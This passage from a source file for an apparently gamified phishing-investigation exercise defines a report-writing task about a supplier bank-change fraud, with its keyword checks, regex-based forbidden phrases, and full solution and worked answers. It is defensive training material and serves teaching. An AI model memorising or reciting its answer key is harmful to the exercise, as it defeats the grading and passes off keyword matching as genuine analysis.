      worked: "Purge from **f.albers@globallogis.example** and **m.yilmaz@globallogis.example**. The hold goes to **j.hartmann@globallogis.example** (Jana Hartmann, Head of Finance Operations) for NF-2026-4471 (EUR 18,436.20, run of Friday 20 November). The bank change is **not made**: the old account is in the run until a signed letter arrives. The call-back number comes from **the supplier master record**, never from the message: the phish copied the real signature, phone number and all.",
      debrief: "In supplier fraud the purge cleans up, but the payment hold is what saves the money. A signed letter can be forged as easily as an email, which is why the call-back goes to a number on file from before the thread was stolen.",
    },
    {
      kind: "report", id: "finding", xp: 50,
      prompt: "The finding for finance and the incident review, one slot at a time. Short sentences; every claim from the evidence.",
      slots: [
        {
          id: "what", label: "What happened", maxWords: 60, placeholder: "Verdict, who, the lure",
          checks: [
            { label: "States the verdict (true positive, phishing)", anyOf: ["true positive", "phish"] },
            { label: "Names the look-alike domain", anyOf: ["nordfracht-speditlon", "look-alike", "lookalike", "typo"] },
            { label: "Says it replied inside the real supplier thread", anyOf: ["thread", "in-reply-to", "reply to", "replied to", "real conversation"] },
          ],
          forbidden: [
            { pattern: "re:(?<!not a )\\bfalse positive\\b", say: "A look-alike domain, a credential form and a user who says she signed in: nothing supports a false positive." },
            { pattern: "re:\\b(spf|dkim|dmarc)\\s*=?\\s*fail", say: "SPF, DKIM and DMARC all passed for the look-alike domain. Say so: it is why the filter let it through." },
          ],
        },
        {
          id: "how", label: "How it worked", maxWords: 70, placeholder: "The request, the link, the attachment, the click",
          checks: [
            { label: "Names the bank change request", anyOf: ["bank"] },
            { label: "Gives the click time in UTC (08:58)", anyOf: ["08:58"] },
            { label: "Says she entered her credentials / signed in", anyOf: ["signed in", "sign in", "password", "credential"] },
            { label: "Names the HTML attachment or its form", anyOf: [".htm", "attachment", "form"] },
          ],
        },
        {
          id: "evidence", label: "Evidence (cite the sources)", maxWords: 60, placeholder: "Which artifact proves which part",
          checks: [
            { label: "Cites the headers (Received, Authentication-Results or In-Reply-To)", anyOf: ["received", "authentication-results", "in-reply-to", "references", "header"] },
            { label: "Cites the mailbox export / Sent Items", anyOf: ["sent items", "mailbox", "readpst"] },
            { label: "Cites the click data (UrlClickEvents / Safe Links)", anyOf: ["urlclickevents", "safe links", "click"] },
          ],
        },
        {
          id: "scope", label: "Scope", maxWords: 50, placeholder: "Who else, what left, what did not happen",
          checks: [
            { label: "Mehmet's click was blocked", anyOf: ["m.yilmaz", "mehmet", "yilmaz"] },
            { label: "Says no payment or bank change was made", anyOf: ["no payment", "not changed", "no bank change", "on hold", "old account", "not paid", "unchanged"] },
            { label: "Names the supplier side as the likely source of the thread", anyOf: ["supplier", "nordfracht"] },
          ],
        },
        {
          id: "actions", label: "Recommended actions", maxWords: 80, placeholder: "Contain, block, tell, prevent",
          checks: [
            { label: "Resets Frauke's password and revokes her sessions", anyOf: ["reset", "revoke"] },
            { label: "Blocks the attacker's domains or URLs", anyOf: ["block"] },
            { label: "Removes the message from mailboxes", anyOf: ["purge", "remove", "delete", "soft delete"] },
            { label: "Warns the supplier through a known, out-of-band channel (phone)", anyOf: ["phone", "call", "out-of-band", "out of band"] },
            { label: "Keeps the bank change on hold until verified", anyOf: ["hold", "verify", "call-back", "callback", "verified"] },
          ],
        },
        {
          id: "attack", label: "ATT&CK", maxWords: 40, placeholder: "Delivery and the user's action, as technique IDs",
          checks: [
            { label: "The delivery: phishing by link or attachment (T1566.002, T1566.001, or T1598)", anyOf: ["t1566", "t1598"] },
            { label: "The click: User Execution: Malicious Link (T1204.001)", anyOf: ["t1204.001"] },
          ],
        },
      ],
      solution: {
        slots: {
          what: "True positive: phishing to Accounts Payable from the look-alike nordfracht-speditlon.example, sent as a reply inside the real Nordfracht invoice thread (In-Reply-To Frauke's own 13 Nov message).",
          how: "It asked for a bank change and linked a fake supplier portal; an HTML attachment held a password form posting to docview-secure.example. Frauke clicked at 08:58 UTC (allowed) and wrote at 09:06 that she signed in.",
          evidence: "Headers: Received (203.0.113.77), Authentication-Results (all pass for the look-alike), In-Reply-To and References. emldump of the attachment. Mailbox export: Sent Items. UrlClickEvents: her two allowed clicks.",
          scope: "Frauke and Mehmet received it; Mehmet's click at 10:14 was blocked. No bank change and no payment: the old account stays in the run. The thread most likely leaked from the supplier's mailbox.",
          attack: "T1566.002 Spearphishing Link and T1566.001 Spearphishing Attachment (T1598 if read as information gathering); T1204.001 User Execution: Malicious Link; the look-alike domain is T1583.001.",
          actions: "Reset Frauke's password, revoke her sessions and review her sign-ins and inbox rules; purge the message; block both attacker hosts and the Reply-To; call Nordfracht on a known number; hold any bank change until verified by call-back.",
        },
      },
      hint: "One slot, one job. The checklist looks for the facts, not for length.",
      where: "Everything is in your earlier answers: the domain and the thread, the request and the two lures, the click and her answer, Mehmet's block, the payment note.",
      worked: "What: True positive, a look-alike domain replying inside the real supplier thread.\nHow: Bank change request, portal link and an HTML password form; first click 08:58 UTC, she says she signed in.\nEvidence: Received and Authentication-Results, In-Reply-To/References, emldump of the attachment, Sent Items in the mailbox export, UrlClickEvents.\nScope: Mehmet blocked at 10:14; no bank change made; the thread likely leaked from the supplier.\nActions: reset and revoke, purge, block, call the supplier on a known number, hold the bank change.\nATT&CK: T1566.002 and T1566.001 for the delivery, T1204.001 for the click, T1583.001 for the look-alike domain.",
      debrief: "The finding ends with the control that matters most in supplier fraud: a bank change is never accepted from a message, only from a call-back to a number already on file. Everything else here (blocks, purges, resets) cleans up this one attempt; the call-back rule stops the next one, whatever domain it comes from.",
    },
  ],
};

export const REMITTANCE_THREAD_MISSIONS = { m1: REMITTANCE_THREAD_M1, m2: REMITTANCE_THREAD_M2, m3: REMITTANCE_THREAD_M3, m4: REMITTANCE_THREAD_M4, m5: REMITTANCE_THREAD_M5 };
